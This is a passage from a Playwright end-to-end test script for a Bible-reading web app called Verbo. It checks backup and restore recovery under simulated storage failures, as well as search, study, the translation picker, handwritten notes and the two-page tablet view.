 p.wait_for_timeout(1500);x=p.evaluate(saved);assert 'nqa1' in x and 'QA' in x and 'Mine' in p.evaluate("localStorage.getItem('verbo-folders')");WAS="(async()=>{const d=await new Promise(r=>{const q=indexedDB.open('verbo-lib');q.onsuccess=()=>r(q.result)});const v=await new Promise(r=>{const q=d.transaction('meta').objectStore('meta').getAllKeys();q.onsuccess=()=>r(q.result)});d.close();return v.includes('bkWas')})()";assert not p.evaluate(WAS)
 p.evaluate("""async()=>{const d=await new Promise(r=>{const q=indexedDB.open('verbo-lib');q.onsuccess=()=>r(q.result)});await new Promise(r=>{const t=d.transaction('meta','readwrite');t.objectStore('meta').put({'verbo-qa':'old'},'bkWas');t.oncomplete=r});d.close();localStorage.setItem('verbo-qa','new');localStorage.setItem('vb-rjp','{"id":"never","db":1}')}""");p.reload(wait_until='domcontentloaded');p.wait_for_function("!localStorage.getItem('vb-rjp')&&localStorage.getItem('verbo-qa')==='old'");p.wait_for_timeout(1500);assert not p.evaluate(WAS)
 # its safety copy is gone or belongs to another restore: Verbo says so, and guesses nothing
 for was in [None,{'id':'other','was':{'verbo-qa':'wrong'}}]:
  p.evaluate("""async was=>{const d=await new Promise(r=>{const q=indexedDB.open('verbo-lib');q.onsuccess=()=>r(q.result)});await new Promise(r=>{const t=d.transaction('meta','readwrite'),m=t.objectStore('meta');if(was)m.put(was,'bkWas');else m.delete('bkWas');t.oncomplete=r});d.close();localStorage.setItem('verbo-qa','new');localStorage.setItem('vb-rjp','{"id":"never","db":1}')}""",was);p.reload(wait_until='domcontentloaded');d=p.get_by_role('dialog').filter(has_text='A restore didn\u2019t finish');d.get_by_text('Your notes are as they were').wait_for();assert p.evaluate("[localStorage.getItem('verbo-qa'),localStorage.getItem('vb-rjp')]")==['new',None];d.get_by_role('button',name='Done').last.click();p.wait_for_timeout(400)
 p.evaluate("localStorage.removeItem('verbo-qa')")
 print('A restore with no room for its safety copy',flush=True);c.close()
 # a restore that fails, and then can't put the settings back: it never says nothing was changed, and the next start does it. What changed since is left alone
 for since in [False,True]:
  c,p=init(b,fresh=True);p.on('dialog',lambda d:d.accept());p.evaluate("""()=>{localStorage.setItem('verbo-folders','[{"id":"mine","n":"Mine"}]');const s=Storage.prototype.setItem,u=IDBObjectStore.prototype.put;Storage.prototype.setItem=function(k,v){if(window.__no&&k==='verbo-folders')throw new DOMException('full','QuotaExceededError');return s.call(this,k,v)};IDBObjectStore.prototype.put=function(v,k){if(k==='bkLs'){window.__no=1;throw new DOMException('stopped','UnknownError')}return u.call(this,v,k)}}""")
  p.get_by_role('button',name='Open menu').last.click();p.get_by_role('button',name=re.compile('^Offline and backup')).last.click();give();d=p.get_by_role('dialog').filter(has_text='Backup not restored');d.get_by_text('Some settings still have to be put back').wait_for();assert d.get_by_text('Nothing was changed').count()==0 and 'QA' in p.evaluate("localStorage.getItem('verbo-folders')") and p.evaluate("Object.keys(JSON.parse(localStorage.getItem('vb-rjp')).was).join()")=='verbo-folders'
  if since: p.evaluate("window.__no=0;localStorage.setItem('verbo-folders','[{\"id\":\"new\",\"n\":\"Since\"}]')")
  p.goto(URL.rsplit('/',1)[0]+'/manifest.json');p.goto(URL,wait_until='domcontentloaded');p.wait_for_function("window.__vbApp&&__vbApp.state.notesReady===true&&!localStorage.getItem('vb-rjp')");p.wait_for_timeout(1200);F=p.evaluate("localStorage.getItem('verbo-folders')");assert ('Since' if since else 'Mine') in F and 'QA' not in F,F;c.close()
 print('Settings that could not be put back come back at the next start',flush=True)
 # a phone that can't store files as they are, with little room: the second try has a safety copy of its own
 c,p=init(b,fresh=True);p.on('dialog',lambda d:d.accept());p.evaluate("""()=>{localStorage.setItem('verbo-folders','[{"id":"mine","n":"Mine"}]');const s=Storage.prototype.setItem,u=IDBObjectStore.prototype.put,D=IDBObjectStore.prototype.delete;window.__L=[];Storage.prototype.setItem=function(k,v){if(k==='vb-rjp'){if(v.length>60)throw new DOMException('full','QuotaExceededError');__L.push('mark '+JSON.parse(v).id)}return s.call(this,k,v)};IDBObjectStore.prototype.delete=function(k){if(k==='bkWas')__L.push('gone');return D.call(this,k)};IDBObjectStore.prototype.put=function(v,k){if(k==='bkWas')__L.push('copy '+v.id);if(v instanceof Blob){throw new DOMException('no blobs','DataCloneError')}return u.call(this,v,k)};addEventListener('pagehide',()=>s.call(sessionStorage,'qaL',JSON.stringify(__L)))}""")
 p.get_by_role('button',name='Open menu').last.click();p.get_by_role('button',name=re.compile('^Offline and backup')).last.click()
 with p.expect_event('domcontentloaded',timeout=30000): give()
 p.wait_for_timeout(1500);x=p.evaluate(saved);assert 'nqa1' in x and 'fqa1' in x,x;L=json.loads(p.evaluate("sessionStorage.getItem('qaL')"));copies=[q[5:] for q in L if q.startswith('copy')];assert len(copies)==2 and copies[0]!=copies[1] and L[-1]=='gone' and L[-2]=='mark '+copies[1],L
 print('A second try of a restore has its own safety copy',flush=True);c.close()
 # The phone dies just after a restore: localStorage was not kept yet, the notes were. Verbo puts the highlights back once, and leaves later changes alone.
 c,p=init(b,fresh=True);p.on('dialog',lambda d:d.accept());p.get_by_role('button',name='Open menu').last.click();p.get_by_role('button',name=re.compile('^Offline and backup')).last.click()
 HL="(()=>{try{return JSON.parse(localStorage.getItem('verbo-read')).hl['Psalms 23:1']||null}catch(e){return null}})()"
 with p.expect_event('domcontentloaded',timeout=30000): give()
 p.wait_for_timeout(1500);assert p.evaluate(HL)=='y'
 p.goto(URL.rsplit('/',1)[0]+'/manifest.json');q=c.new_page();q.goto(URL.rsplit('/',1)[0]+'/manifest.json');q.evaluate("()=>{localStorage.removeItem('verbo-read');localStorage.removeItem('verbo-folders');localStorage.removeItem('vb-rj')}");q.close()
 p.goto(URL,wait_until='domcontentloaded');p.wait_for_function(HL+"==='y'");p.wait_for_function("localStorage.getItem('vb-rj')&&/QA/.test(localStorage.getItem('verbo-folders'))");p.wait_for_timeout(2500)
 # and the other way round: the settings were written, but Verbo closed before the notes were kept. Then what was here comes back
 p.evaluate("""()=>{const was={};for(const k of ['verbo-read','verbo-folders','verbo-qa'])was[k]=localStorage.getItem(k);window.name=JSON.stringify(was);localStorage.setItem('vb-rjp',JSON.stringify({id:'never',was}));__vbApp._rdHold=true;localStorage.setItem('verbo-folders','[]');localStorage.setItem('verbo-qa','new')}""")
 p.reload(wait_until='domcontentloaded');p.wait_for_function("!localStorage.getItem('vb-rjp')&&localStorage.getItem('verbo-qa')===null&&localStorage.getItem('verbo-folders')===JSON.parse(window.name)['verbo-folders']");p.wait_for_timeout(1500)
 p.evaluate("""async()=>{const id='kept',d=await new Promise(r=>{const q=indexedDB.open('verbo-lib');q.onsuccess=()=>r(q.result)});await new Promise(r=>{const t=d.transaction('meta','readwrite');t.objectStore('meta').put({id,at:Date.now(),kept:[]},'bkLs');t.oncomplete=r});d.close();localStorage.setItem('vb-rj',id);localStorage.setItem('verbo-qa','new');localStorage.setItem('vb-rjp',JSON.stringify({id,was:{'verbo-qa':'old'}}))}""")
 p.reload(wait_until='domcontentloaded');p.wait_for_function("!localStorage.getItem('vb-rjp')");p.wait_for_timeout(800);assert p.evaluate("localStorage.getItem('verbo-qa')")=='new';p.evaluate("localStorage.removeItem('verbo-qa')")
 p.evaluate("()=>{const r=JSON.parse(localStorage.getItem('verbo-read'));r.hl['Psalms 23:1']='g';localStorage.setItem('verbo-read',JSON.stringify(r))}");p.goto(URL.rsplit('/',1)[0]+'/manifest.json');p.goto(URL,wait_until='domcontentloaded');p.wait_for_timeout(2500);assert p.evaluate(HL)=='g',p.evaluate(HL)
 c.close();print('A phone that dies after a restore keeps the highlights',flush=True)
 # Search, then Study: the reader behind it is at the verse too. Closing a book in the Library goes back to that book, though the list moved.
 for w in (390,1363):
  c,p=init(b,width=w);p.get_by_role('button',name='Search',exact=True).last.click();p.locator('input:visible').first.fill('John 3:16');p.get_by_role('button',name=re.compile('^Study')).first.click()
  p.wait_for_function("()=>{const e=document.querySelector('.rscroll .verse[data-v=\"16\"]');if(!e)return false;const t=e.getBoundingClientRect().top;return t>0&&t<innerHeight-60}");c.close()
 c,p=init(b,width=1363);p.get_by_role('button',name='Library',exact=True).last.click();p.get_by_role('button',name=re.compile('^Dictionaries')).first.click()
 x=p.locator('[data-fid] button:not([tabindex="-1"]):visible').filter(has_text='International Standard').last;x.focus();p.keyboard.press('Enter');p.get_by_role('dialog').first.wait_for();p.wait_for_timeout(500);p.keyboard.press('Escape')
 p.wait_for_function("()=>/^International Standard/.test(document.activeElement.innerText||'')");c.close()
 print('Study moves the reader; closing a book returns to it',flush=True)
 # The Study version chooser is local to the drawer: search, choose, move, compare, cancel, close and reopen.
 for theme,width in [('paper',390),('dark',320)]:
  c,p=init(b,theme,width)
  p.evaluate("__vbApp.openPassage('Isaiah',53,5)")
  p.wait_for_function("__vbApp.state.book==='Isaiah'&&__vbApp.state.ch===53")
  p.evaluate("__vbApp.setState({overlay:'study',studyScope:'verse',studyTab:'words',studyV:5})")
  d=p.get_by_role('dialog',name='Study',exact=True);d.wait_for()
  d.get_by_role('button',name=re.compile('^Bible version:')).click()
  picker=p.get_by_role('dialog',name='Bible version for Study');picker.get_by_role('searchbox').fill('King James')
  picker.get_by_role('button',name=re.compile('KJV.*King James')).click()
  d.get_by_role('button',name=re.compile('^Bible version: KJV — King James')).wait_for()
  expected=json.loads((ROOT/'data/kjv/22.json').read_text())['53'][4]
  p.wait_for_function("t=>document.querySelector('.sheet[aria-label=Study] .vtxt span')?.textContent===t",arg=expected)
  assert p.evaluate("__vbApp.state.ver")=='BSB'
  assert d.get_by_role('tab',name='Words').get_attribute('aria-selected')=='true'
  d.get_by_role('button',name='Next verse').click();d.get_by_text('Isaiah 53:6',exact=True).wait_for()
  d.get_by_role('button',name='Previous verse').click();d.get_by_text('Isaiah 53:5',exact=True).wait_for()
  d.get_by_role('tab',name='Compare').click()
  d.locator('.stver-row',has_text='King James Version').locator('p.lit').wait_for()
  d.locator('.stver-row',has_text='Berean Standard Bible').locator('p.lit').wait_for()
  assert d.locator('.stver-row').first.locator('b').inner_text()=='KJV'
  d.get_by_role('button',name=re.compile('^Bible version:')).click();picker.get_by_role('button',name='Close',exact=True).click()
  assert d.get_by_role('tab',name='Compare').get_attribute('aria-selected')=='true'
  d.get_by_role('button',name='Close study').click()
  p.evaluate("__vbApp.setState({overlay:'study',studyScope:'verse',studyTab:'words',studyV:5})")
  d.get_by_role('button',name=re.compile('^Bible version: BSB — Berean Standard')).wait_for()
  c.close()
 print('Study translation picker and Compare',flush=True)
 # A verse opened from Search on a fresh start is on screen, also after the chapter above it is added, and stays there. A Hebrew number shows the real count.
 for q,n in (('Romans 8:28',28),('Psalm 23:4',4),('Romans 8:31',31),('John 8:32',32)):
  c,p=init(b,fresh=True);p.get_by_role('button',name='Search',exact=True).last.click();p.locator('input:visible').first.fill(q);p.locator('.scroll button').filter(has_text=re.compile('^Read$')).first.click();p.locator('.rscroll .chpv.pv').first.wait_for();p.wait_for_timeout(1500)
  y=p.evaluate("n=>[...document.querySelectorAll('.rscroll .verse[data-v=\"'+n+'\"]')].filter(e=>!e.closest('.chpv')).map(e=>Math.round(e.getBoundingClientRect().top))",n);assert y and 60<y[0]<770,(q,y);c.close()
 c,p=init(b);p.get_by_role('button',name='Search',exact=True).last.click();i=p.locator('input:visible').first
 for q,n in (('G26','Bible 106'),('H430','Bible 2,248')): i.fill(q);p.locator('.srtop .chip',has_text=n).wait_for();p.wait_for_timeout(1500);assert p.locator('.srtop .chip',has_text='Bible').inner_text()==n,(q,p.locator('.srtop .chip',has_text='Bible').inner_text())
 c.close();print('Search lands on the verse, and counts are real',flush=True)
 # Research editions: references open the verse drawer and closing it keeps the place; ranges into another chapter stay whole; a new chapter starts at its top.
 c,p=init(b);p.get_by_role('button',name='Library',exact=True).last.click();p.locator('[data-fid="deut"] button:not([tabindex="-1"])').last.click();p.get_by_role('button',name='Open',exact=True).last.click()
 body=p.locator('.page .pbody');ch=lambda n:p.locator('.page .chips[aria-label="Chapter"] button').filter(has_text=re.compile(f'^{n}$')).click()
 ch(17);r=p.locator('.page article a.uref',has_text='1 Kgs 10:26–11:8');r.scroll_into_view_if_needed();p.wait_for_timeout(300);y=body.evaluate('e=>e.scrollTop');assert y>300,y
 r.click();d=p.locator('[role=dialog]:visible');d.get_by_text('Solomon accumulated').wait_for();assert '1 Kgs 10:26–11:8' in d.inner_text();p.keyboard.press('Escape');d.wait_for(state='hidden');assert abs(body.evaluate('e=>e.scrollTop')-y)<3
 ch(6);p.get_by_text('Deuteronomy 6:5',exact=True).wait_for();assert body.evaluate('e=>e.scrollTop')==0;t=body.inner_text();assert 'as a generic formula for earning salvation.' in t and 'Deuteronomy 6:4–9' in t
 assert p.locator('.page article a.uref',has_text='6:4').first.get_attribute('data-ref').startswith('Deuteronomy 6:4');c.close()
 # A dictionary reference that goes on from the one before (Genesis 12:7; 13:18) opens in the same Bible book.
 c,p=init(b);p.get_by_role('button',name='Library',exact=True).last.click();p.locator('[data-fid="smith"] button:not([tabindex="-1"])').last.click();p.get_by_role('button',name='Open',exact=True).last.click()
 p.locator('.page input:visible').first.fill('Altar');p.locator('.page button:visible',has_text=re.compile('^Altar')).first.click();p.locator('.page button:visible',has_text='Smith’s').first.click();p.locator('.page .uref:visible',has_text=re.compile('^13:18')).first.click();p.locator('[role=dialog]:visible').get_by_text('Hebron').wait_for();c.close()
 print('Research editions and dictionaries open the right verses',flush=True)
 # the last search result: its buttons stay in sight and a tap reaches them (the switched-off arrow once covered the whole card)
 c=b.new_context(viewport={'width':390,'height':844},service_workers='block',reduced_motion='reduce',has_touch=True);p=c.new_page();p.set_default_timeout(12000);p.on('pageerror',lambda e:page_errors.append(str(e)))
 p.add_init_script("localStorage.setItem('verbo-welcomed','1');");p.goto(URL,wait_until='domcontentloaded');p.locator('.hqtab').first.wait_for()
 p.locator('.navb',has_text='Search').click();p.locator('input:visible').first.fill('angels to Abraham');p.keyboard.press('Enter');p.get_by_text(re.compile('^Luke 16:22')).first.click();p.locator('.lka',has_text='Open').wait_for()
 nx=p.locator('.sheet').get_by_role('button',name='Next result')
 for _ in range(60):
  if not nx.count() or nx.is_disabled():break
  nx.tap()
 f=p.locator('.lkacts').bounding_box();assert f['y']+f['height']<=846,f
 for w in ('Open','Copy','Add note'):p.locator('.lka',has_text=w).click(trial=True)
 if nx.count():p.locator('.sheet').get_by_role('button',name='Previous result').click(trial=True)
 assert p.locator('.sheet .tbarr').evaluate_all("l=>l.every(e=>getComputedStyle(e).position!=='static')")
 p.keyboard.press('Escape');p.locator('.navb',has_text='Search').click();p.locator('input:visible').first.fill('Ecclesiastes 3');p.keyboard.press('Enter');p.locator('.pill.pri:visible',has_text='Read').first.click()
 p.wait_for_function("[...document.querySelectorAll('.rinf [data-chh]')].map(e=>e.dataset.chh.split(' ').pop()).join().includes('1,2,3,4,5')")
 print('The last search result can still be used',flush=True);c.close()
 # chrome only: the testing tool can't do this in Safari's engine
 # swiping without a pause goes on from book to book, down and up, also in Compare and when the next book arrives late
 c=b.new_context(viewport={'width':390,'height':844},service_workers='block',reduced_motion='reduce',has_touch=True,is_mobile=True);p=c.new_page();p.set_default_timeout(12000);p.on('pageerror',lambda e:page_errors.append(str(e)))
 p.route('**/data/bsb/20.json',lambda r:(time.sleep(1.5),r.continue_())[1]);p.add_init_script("localStorage.setItem('verbo-welcomed','1');");p.goto(URL,wait_until='domcontentloaded');p.locator('.hqtab').first.wait_for()
 p.locator('.navb',has_text='Search').click();p.locator('input:visible').first.fill('Proverbs 30');p.keyboard.press('Enter');p.locator('.pill.pri:visible',has_text='Read').first.click();p.locator('.rinf').first.wait_for()
 p.get_by_role('button',name='Reading options').click();p.get_by_role('radio',name=re.compile('^Compare')).click();p.locator('.cmpsc').wait_for();p.keyboard.press('Escape');p.locator('.sheet').wait_for(state='detached')
 cd=c.new_cdp_session(p);touch=lambda t,y=None:cd.send('Input.dispatchTouchEvent',{'type':t,'touchPoints':[] if y is None else [{'x':200,'y':y}]})
 def swipe(a,z):
  touch('touchStart',a)
  for k in range(1,7):touch('touchMove',a+(z-a)*k/6)
  touch('touchEnd');p.wait_for_timeout(70)
 here=lambda:p.evaluate("()=>{const e=document.querySelector('.cmpsc'),t=e.getBoundingClientRect().top;let k='';e.querySelectorAll('[data-chh]').forEach(h=>{if(!k||h.getBoundingClientRect().top<t+160)k=h.dataset.chh});return k}")
 for _ in range(90):
  swipe(740,120) # also from the empty rest of a chapter's last page
  if here()=='Ecclesiastes 2':break
 assert here()=='Ecclesiastes 2',here()
 for _ in range(90):
  swipe(200,800)
  if here().startswith('Proverbs'):break
 assert here().startswith('Proverbs'),here()
 print('Swiping without a pause goes on from book to book, both ways',flush=True);c.close()
 # chrome only ends
 # note tools in a column, line spacing and paper kept with the page, emojis, and the cursor in every new note
 c=b.new_context(viewport={'width':1280,'height':800},service_workers='block',reduced_motion='reduce');p=c.new_page();p.set_default_timeout(12000);p.on('pageerror',lambda e:page_errors.append(str(e)));p.on('dialog',lambda d:d.accept())
 p.add_init_script("localStorage.setItem('verbo-welcomed','1');");p.goto(URL,wait_until='domcontentloaded');p.locator('.hqtab').first.wait_for();p.locator('.navb',has_text='Journal').click()
 def newnote(word):
  p.get_by_role('button',name='New',exact=True).last.click();p.get_by_text('Note',exact=True).last.click();p.wait_for_function("document.activeElement.className==='ned'");p.keyboard.type(word);p.wait_for_timeout(700)
 plain=lambda:p.locator('.ned').evaluate('e=>getComputedStyle(e).lineHeight')
 newnote('Old page');was=plain();p.get_by_role('button',name='Close',exact=True).first.click();newnote('New page');assert p.locator('.ned').inner_text().strip()=='New page';assert p.locator('.ned-page.ned-w .ned-bar small',has_text='Checklist').is_visible()
 p.get_by_role('button',name='Line spacing and paper').click();p.locator('.npg button',has_text='Wide').click();p.locator('.npg button',has_text='Lines').click();p.get_by_role('button',name='Emoji',exact=True).click();p.locator('.emo-c').first.click();p.wait_for_timeout(900);assert plain()=='32px',plain()
 text=p.locator('.ned').inner_text().strip();assert text.startswith('New page') and len(text)>8,text
 p.get_by_role('button',name='Close',exact=True).first.click();p.reload(wait_until='domcontentloaded');p.locator('.navb').first.wait_for();p.locator('.navb',has_text='Journal').click()
 p.locator('.scroll').get_by_text('New page').first.click();p.locator('.ned-page.npg-l').wait_for();assert plain()=='32px';p.get_by_role('button',name='Close',exact=True).first.click()
 p.locator('.scroll').get_by_text('Old page').first.click();p.locator('.ned',has_text='Old page').wait_for();assert plain()==was and p.locator('.ned-page.npg-on').count()==0;p.get_by_role('button',name='Close',exact=True).first.click()
 newnote('Third page');p.locator('.ned-page.npg-l').wait_for()
 p.get_by_role('button',name='Close',exact=True).first.click()
 # handwriting: written, undone, erased, saved in the note and the same after a reload; a note with only handwriting is kept, an empty one is not
 inks=lambda:p.evaluate("()=>[...document.querySelectorAll('.ned figure.nink')].map(f=>f.querySelector('svg>g:last-of-type').children.length)")
 def stroke(i,x=30,y=26,to=160):
  p.locator('.ned figure.nink').nth(i).scroll_into_view_if_needed();r=p.locator('.ned figure.nink').nth(i).bounding_box();p.mouse.move(r['x']+x,r['y']+y);p.mouse.down()
  for k in range(1,21):p.mouse.move(r['x']+x+to*k/20,r['y']+y+(8 if k%4<2 else -8))
  p.mouse.up()
 p.get_by_role('button',name='New',exact=True).last.click();p.get_by_text('Devotion',exact=True).last.click();p.locator('.ned [data-hint]').first.wait_for()
 p.get_by_role('button',name='Write by hand on the page').click();p.locator('.inkh .mb-wb').wait_for();assert inks()==[0,0,0,0],inks()
 w=[float(x.get_attribute('aria-label').split()[-1]) for x in p.locator('.inkh .mb-wp').all()[:3]];assert w[0]<w[1]<w[2],w
 stroke(0);stroke(0,220);stroke(2);assert inks()==[2,0,1,0],inks()
 p.get_by_role('button',name='Undo',exact=True).click();assert inks()==[2,0,0,0];p.get_by_role('button',name='Redo',exact=True).click();assert inks()==[2,0,1,0]
 p.get_by_role('button',name='Eraser').click();p.locator('.ned figure.nink').first.scroll_into_view_if_needed();r=p.locator('.ned figure.nink').first.bounding_box()
 def rubit(): p.evaluate("document.querySelector('.ned-body').scrollTop=0");p.wait_for_timeout(250);q=p.locator('.ned figure.nink').first.bounding_box();assert p.evaluate("([x,y])=>!!document.elementFromPoint(x,y).closest('figure.nink')",[q['x']+300,q['y']+6]);p.mouse.move(q['x']+300,q['y']+6);p.mouse.down();p.mouse.move(q['x']+300,q['y']+60);p.mouse.up() # one quick move: the eraser takes what lies between. From the top of the page: scrolled a little, the first piece lies under the date row and the press lands there (v328, v348)
 cuts=lambda:p.evaluate("document.querySelector('.ned figure.nink svg>g:last-of-type').querySelectorAll('path').length");n0=cuts();rubit();assert inks()==[2,0,1,0] and cuts()==n0+1,(inks(),n0,cuts());p.get_by_role('button',name='Undo',exact=True).click();assert cuts()==n0
 p.get_by_role('button',name='Shapes').click();p.get_by_role('button',name='Circle').click();stroke(2,240);assert inks()==[2,0,2,0],inks()
 ink=p.evaluate("()=>[...document.querySelectorAll('.ned figure.nink svg>g:last-of-type')].map(g=>g.innerHTML.split(' class=\"nk-on\"').join('')).filter(Boolean)");p.get_by_role('button',name='Finish').click();p.locator('.ned').wait_for(state='detached');p.wait_for_timeout(500)
 p.reload(wait_until='domcontentloaded');p.locator('.navb').first.wait_for();p.locator('.navb',has_text='Journal').click();p.locator('.scroll').get_by_text('SOAP',exact=True).last.click();p.locator('.ned figure.nink').first.wait_for()
 assert p.evaluate("()=>[...document.querySelectorAll('.ned figure.nink svg>g:last-of-type')].map(g=>g.innerHTML)")==ink and p.locator('.ned').get_attribute('contenteditable')=='true'
 # the cursor goes to the next line after a section: under the writing, and in the space above the next heading
 at=lambda:p.evaluate("()=>{const n=getSelection().anchorNode,b=(n.nodeType===3?n.parentElement:n).closest('p'),x=b.previousElementSibling,y=b.nextElementSibling;return [b.textContent,x.nodeName,y?y.textContent:'']}")
 p.locator('.ned figure.nink + p').first.click();assert at()==['','FIGURE','Observation'],at();p.keyboard.type('Typed below')
 h=p.locator('.ned h2',has_text='Observation').bounding_box();p.mouse.click(h['x']+200,h['y']+8);p.wait_for_function("()=>{const n=getSelection().anchorNode;return !(n.textContent||'').trim()}");assert at()==['','P','Observation'],at();p.keyboard.type('Next line')
 # also under a question that is still empty: the question stays, the cursor goes below it; and the screen cannot be zoomed wider than it is
 h=p.locator('.ned h2',has_text='Application').bounding_box();p.mouse.click(h['x']+200,h['y']+8);p.wait_for_timeout(200);assert at()==['','P','Application'] and p.locator('.ned p[data-hint^="What does it say"]').evaluate('e=>e.nextElementSibling===getSelection().anchorNode||e.nextElementSibling.contains(getSelection().anchorNode)'),at()
 zoom=lambda:'maximum-scale=1' in p.locator('meta[name=viewport]').get_attribute('content');assert zoom()
 p.get_by_role('button',name='Finish').click();p.locator('.ned').wait_for(state='detached')
 assert not zoom()
 count=lambda:p.evaluate("()=>new Promise(r=>{const q=indexedDB.open('verbo-lib');q.onsuccess=()=>{const t=q.result.transaction('meta').objectStore('meta').get('notes');t.onsuccess=()=>r(t.result.map(n=>n.title))}})")
 was=len(count())
 for write in (False,True):
  p.get_by_role('button',name='New',exact=True).last.click();p.get_by_text('Note',exact=True).last.click();p.locator('.ned').wait_for();p.get_by_role('button',name='Write by hand on the page').click();p.locator('.ned figure.nink').first.wait_for()
  if write:stroke(0)
  p.get_by_role('button',name='Close',exact=True).first.click();p.locator('.ned').wait_for(state='detached');p.wait_for_timeout(600);t=count();assert len(t)==was+write and (not write or 'Handwritten note' in t),(write,t)
 print('Notes: tools in a column, spacing and paper stay with the page, emojis, handwriting',flush=True);c.close()
 # Two pages side by side on a tablet: each its own page; linked three ways; both save, nothing is lost; swap, close and come back
 c=b.new_context(viewport={'width':1180,'height':820},timezone_id='Asia/Manila',reduced_motion='reduce',service_workers='block',has_touch=True);p=c.new_page();p.set_default_timeout(12000);p.on('pageerror',lambda e:page_errors.append(str(e)))
 p.add_init_script("localStorage.setItem('verbo-welcomed','1')");p.goto(URL,wait_until='domcontentloaded');p.locator('.hqx .hqc').wait_for()
 def says(n,t,ms=12000):p.wait_for_function("([n,t])=>{const e=document.querySelector('.sbs-h'+n+' .sbs-t');return !!e&&e.textContent.startsWith(t)}",arg=[n,t],timeout=ms)
 p.locator('.navb',has_text='Read').click();p.locator('.rscroll').wait_for();p.get_by_role('button',name='Reading options').click();p.get_by_role('button',name=re.compile('^Two pages')).click()
 F=p.frame_locator('iframe[title="Right page"]');F.get_by_role('heading',name='Journal').first.wait_for(timeout=20000);f=[x for x in p.frames if 'side=2' in x.url][-1];T=lambda n:p.locator('.sbs-h%d .sbs-t'%n)
 go=lambda w,b,ch:w.evaluate("([b,c])=>__vbApp.openPassage(b,c)",[b,ch]);link=lambda n,w=1:(p.locator('.sbs-h%d .sbs-l'%w).click(),p.locator('.sbs-m').get_by_role('menuitemradio',name=re.compile('^'+n)).click());verse=lambda w:(p.locator('.sbs-h%d .sbs-l'%w).click(),p.get_by_role('menuitemcheckbox',name=re.compile('^Open verse links')).click(),p.keyboard.press('Escape'))
 p.locator('.sbs-r button',has_text='Read').click();F.locator('.rscroll').wait_for();go(p,'Psalms',46);go(f,'Romans',8);says(1,'Psalms 46');says(2,'Romans 8')
 link('Linked');says(1,'Romans 8');assert p.locator('.sbs-l[data-k=same]').count()==2;p.locator('.sbs-h1 .sbs-l').click();assert not p.get_by_role('menuitemcheckbox').count();p.keyboard.press('Escape');assert p.evaluate("document.activeElement.className+document.activeElement.dataset.n")=='sbs-l1';says(1,'Romans 8');p.wait_for_timeout(1700);go(p,'Joshua',1);says(2,'Joshua 1');p.wait_for_timeout(1700);go(f,'Mark',4);says(1,'Mark 4')
 link('On its own',2);verse(1);T(1).click();p.locator('.sbs-r button',has_text='Search').click();p.locator('.srchbox input').first.fill('Jn 3:16');p.keyboard.press('Enter');p.locator('.vb').get_by_role('button',name='Read',exact=True).first.click();says(2,'John 3');says(1,'Search')
 p.locator('.sbs-h1 .sbs-l').click();p.get_by_role('menuitem',name='Move this page to the right').click();says(1,'John 3');says(2,'Search');p.wait_for_function('__sb.vl.join()==="2"');verse(2);assert p.evaluate('__sb.vl.length')==0
 new=lambda w,i:w.evaluate("i=>__vbApp.push('note',{edit:{id:i,title:i,body:'',html:'',ref:'',book:'Other',kind:'note',method:'Blank',tags:[],when:'Just now'}})",i)
 new(p,'left');new(f,'right');p.locator('.ned').click();p.keyboard.type('On the left');F.locator('.ned').click();p.keyboard.type('On the right')
 got=lambda k:p.evaluate("k=>new Promise(r=>{const q=indexedDB.open('verbo-lib');q.onsuccess=()=>{const t=q.result.transaction('meta').objectStore('meta').get(k);t.onsuccess=()=>{r(t.result||[]);q.result.close()}}})",k)
 p.wait_for_timeout(2500);assert {n['id']:n['body'] for n in got('notes')}=={'left':'On the left','right':'On the right'},got('notes')
 p.evaluate("__vbApp.goTab('notes')");p.wait_for_function("__vbApp.state.notes.some(n=>n.id==='right')");p.evaluate("__vbApp.push('note',{edit:Object.assign({},__vbApp.state.notes.find(n=>n.id==='right'))})");p.get_by_text('This note is already open on the other side.').wait_for();assert p.evaluate("__vbApp.state.stack.length")==0
 for w,i in ((p,'b1'),(f,'b2')):w.evaluate("i=>__vbApp.setState({bms:[...__vbApp.state.bms,{id:i,t:1}],ntrash:[...(__vbApp.state.ntrash||[]),{id:'t'+i,deletedAt:Date.now()}],hl:{...__vbApp.state.hl,['John 3:1'+i.slice(1)]:'yellow'}})",i);p.wait_for_timeout(900)
 for w in (p,f):assert w.evaluate("[__vbApp.state.bms.map(x=>x.id).sort().join(),__vbApp.state.ntrash.map(x=>x.id).sort().join(),Object.keys(__vbApp.state.hl).length]")==['b1,b2','tb1,tb2',2]
 p.evaluate("__vbApp.goTab('read')");p.wait_for_timeout(900);p.reload(wait_until='domcontentloaded');F.locator('.vb').wait_for(timeout=20000);says(1,'John 3',9000);says(2,'Note',9000)
 p.set_viewport_size({'width':390,'height':844});p.locator('.sbs').wait_for(state='hidden');p.locator('.rnav').wait_for();p.set_viewport_size({'width':1180,'height':820});p.locator('.sbs').wait_for()
 p.locator('.sbs-h1 .sbs-x').click();p.locator('.sbs').wait_for(state='detached');p.locator('.ned').wait_for();assert 'On the right' in p.locator('.ned').inner_text() and 'viewport-fit=cover' in p.locator('meta[name=viewport]').get_attribute('content')
 print('Two pages side by side: own places, three links, both save, swap, close and come back',flush=True);c.close()
 # Verses that one Bible joins: Compare shows them as one piece beside the other Bible's verses, and every verse is there once
 c,p=init(b)
 for v,v2,labels in (('BSB','ASD',['1\u20133']),('ASD','BSB',['1\u20133']),('CEB','ASD',['1\u20133','1\u20133'])):
  p.evaluate("([v,w])=>{__vbApp.setState({ver:v,ver2:w,layout:'compare'});__vbApp.openPassage('Daniel',5)}",[v,v2]);p.locator('.cmj:has([data-v="1"])').wait_for()
  p.wait_for_function('''n=>[...document.querySelectorAll('.cmj:has([data-v="1"]) .sup')].filter(e=>e.textContent.includes('\u2013')).length===n''',arg=len(labels))
  assert [x for x in p.locator('.cmj:has([data-v="1"])').locator('.sup').all_inner_texts() if '\u2013' in x]==labels
  got=p.evaluate("()=>[...document.querySelectorAll('.cmpsc [data-v]')].map(e=>+e.dataset.v).sort((a,b)=>a-b)");assert got==list(range(1,32)),(v,v2,got)
  assert not p.evaluate("()=>[...document.querySelectorAll('.cmpsc .xrverse-action')].some(e=>!e.textContent.replace(/^[\\d\u2013]+/,'').trim()&&e.querySelector('.sup'))"),'a number with no words'
 p.evaluate("__vbApp.openPassage('Daniel',5,2)");p.locator('.cmj [data-v="1"][data-vmk]').wait_for()
